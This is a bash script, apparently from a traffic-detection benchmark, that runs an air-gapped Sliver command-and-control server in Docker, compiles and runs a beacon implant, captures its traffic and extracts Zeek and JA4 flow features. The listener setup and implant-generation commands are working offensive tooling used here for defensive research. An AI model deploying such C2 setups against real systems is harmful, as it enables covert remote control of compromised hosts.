#!/usr/bin/env bash
set -euo pipefail

RUN="${RUN:-sliver-https-v1}"
TRANSPORT="${TRANSPORT:-https}"
SECONDS_INTERVAL="${SECONDS_INTERVAL:-5}"
JITTER="${JITTER:-20}"
DURATION_SEC="${DURATION_SEC:-120}"
SLIVER_IMAGE="${SLIVER_IMAGE:-covertbench-sliver}"
ZEEK_IMAGE="${ZEEK_IMAGE:-covertbench-zeek}"

if [ "${TRANSPORT}" != "https" ] && [ "${TRANSPORT}" != "mtls" ]; then
    echo "error: TRANSPORT must be 'https' or 'mtls'" >&2
    exit 2
fi

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
SLIVER_DIR="${REPO_ROOT}/corpora/sliver"
CAP_DIR="${REPO_ROOT}/captures/${RUN}"
LOGS_DIR="${CAP_DIR}/logs"
mkdir -p "${LOGS_DIR}"

NET_NAME="covertbench-sliver-lab"
VOL_NAME="covertbench-sliver-bin-${RUN}"
SRV_CTR="covertbench-sliver-srv-${RUN}"
CAP_CTR="covertbench-sliver-cap-${RUN}"
CLI_CTR="covertbench-sliver-cli-${RUN}"

DOCKER_ARCH="amd64"
RAW_ARCH="$(docker info --format '{{.Architecture}}' 2>/dev/null || true)"
if [[ "${RAW_ARCH}" == *arm64* || "${RAW_ARCH}" == *aarch64* ]]; then
    DOCKER_ARCH="arm64"
fi

cleanup() {
    docker rm -f "${CLI_CTR}" "${CAP_CTR}" "${SRV_CTR}" >/dev/null 2>&1 || true
    docker network rm "${NET_NAME}" >/dev/null 2>&1 || true
    docker volume rm -f "${VOL_NAME}" >/dev/null 2>&1 || true
}
trap cleanup EXIT

cleanup

if ! docker image inspect "${SLIVER_IMAGE}" >/dev/null 2>&1; then
    echo "Building ${SLIVER_IMAGE}..."
    docker build -f "${SLIVER_DIR}/Dockerfile.sliver" -t "${SLIVER_IMAGE}" "${SLIVER_DIR}"
fi

docker network create --driver bridge --internal "${NET_NAME}" >/dev/null
docker volume create "${VOL_NAME}" >/dev/null

echo "Starting air-gapped Sliver C2 server (${TRANSPORT}, --internal network)..."
docker run -d \
    --name "${SRV_CTR}" \
    --network "${NET_NAME}" \
    --network-alias covert-srv \
    -v "${VOL_NAME}:/out" \
    "${SLIVER_IMAGE}" \
    sliver-server daemon >/dev/null

sleep 3

if [ "${TRANSPORT}" = "https" ]; then
    LISTEN_CMD="https --lhost 0.0.0.0 --lport 443"
    GEN_FLAG="--http https://covert-srv:443"
else
    LISTEN_CMD="mtls --lhost 0.0.0.0 --lport 443"
    GEN_FLAG="--mtls covert-srv:443"
fi

echo "Configuring listener and compiling offline Linux/${DOCKER_ARCH} beacon inside ephemeral Docker volume..."
docker exec "${SRV_CTR}" bash -c "
set -euo pipefail
sliver-server operator --name lab --lhost 127.0.0.1 --permissions all --output stdout > /tmp/lab.cfg
cat > /tmp/setup.rc <<'EOF'
${LISTEN_CMD}
generate beacon ${GEN_FLAG} --os linux --arch ${DOCKER_ARCH} --seconds ${SECONDS_INTERVAL} --jitter ${JITTER} --skip-symbols --save /out/implant
exit
EOF
sliver-client --config /tmp/lab.cfg --rc /tmp/setup.rc
chmod +x /out/implant
ls -lh /out/implant
"

echo "Starting tcpdump sidecar on Sliver server network (tcp port 443)..."
docker run -d \
    --name "${CAP_CTR}" \
    --network "container:${SRV_CTR}" \
    --cap-add NET_RAW \
    --cap-add NET_ADMIN \
    -v "${CAP_DIR}:/cap" \
    "${ZEEK_IMAGE}" \
    tcpdump -i eth0 -s 0 --immediate-mode -U -w /cap/traffic.pcap 'tcp port 443' >/dev/null

sleep 2

echo "Detonating Sliver ${TRANSPORT} beacon inside air-gapped client container for ${DURATION_SEC}s..."
STARTED_UTC="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
docker run --rm \
    --name "${CLI_CTR}" \
    --network "${NET_NAME}" \
    -v "${VOL_NAME}:/implant:ro" \
    "${ZEEK_IMAGE}" \
    bash -c "timeout -s TERM ${DURATION_SEC} /implant/implant || true"

sleep 2
docker stop -s INT "${CAP_CTR}" >/dev/null 2>&1 || true

cat > "${CAP_DIR}/sliver-manifest.json" <<EOF
{
  "schema_version": "1.0",
  "kind": "sliver-c2-baseline",
  "timestamp_utc": "${STARTED_UTC}",
  "sliver_image": "${SLIVER_IMAGE}",
  "transport": "${TRANSPORT}",
  "beacon_seconds": ${SECONDS_INTERVAL},
  "beacon_jitter": ${JITTER},
  "duration_sec": ${DURATION_SEC},
  "network_mode": "docker-internal-airgapped"
}
EOF

cleanup

echo "Running offline Zeek + JA4..."
docker run --rm -v "${REPO_ROOT}:/work" -w /work "${ZEEK_IMAGE}" \
    zeek -C -r "/work/captures/${RUN}/traffic.pcap" \
    LogAscii::use_json=T \
    "Log::default_logdir=/work/captures/${RUN}/logs" \
    packages

if [ ! -x "${REPO_ROOT}/bin/probe" ]; then
    (cd "${REPO_ROOT}" && make build)
fi

echo "Extracting FlowFeatures JSON..."
"${REPO_ROOT}/bin/probe" \
    -logs "${LOGS_DIR}" \
    -pcap "${CAP_DIR}/traffic.pcap" \
    -out "${CAP_DIR}/features.json"

echo "Done: captures/${RUN}/traffic.pcap and captures/${RUN}/features.json (ephemeral implant volume destroyed)."
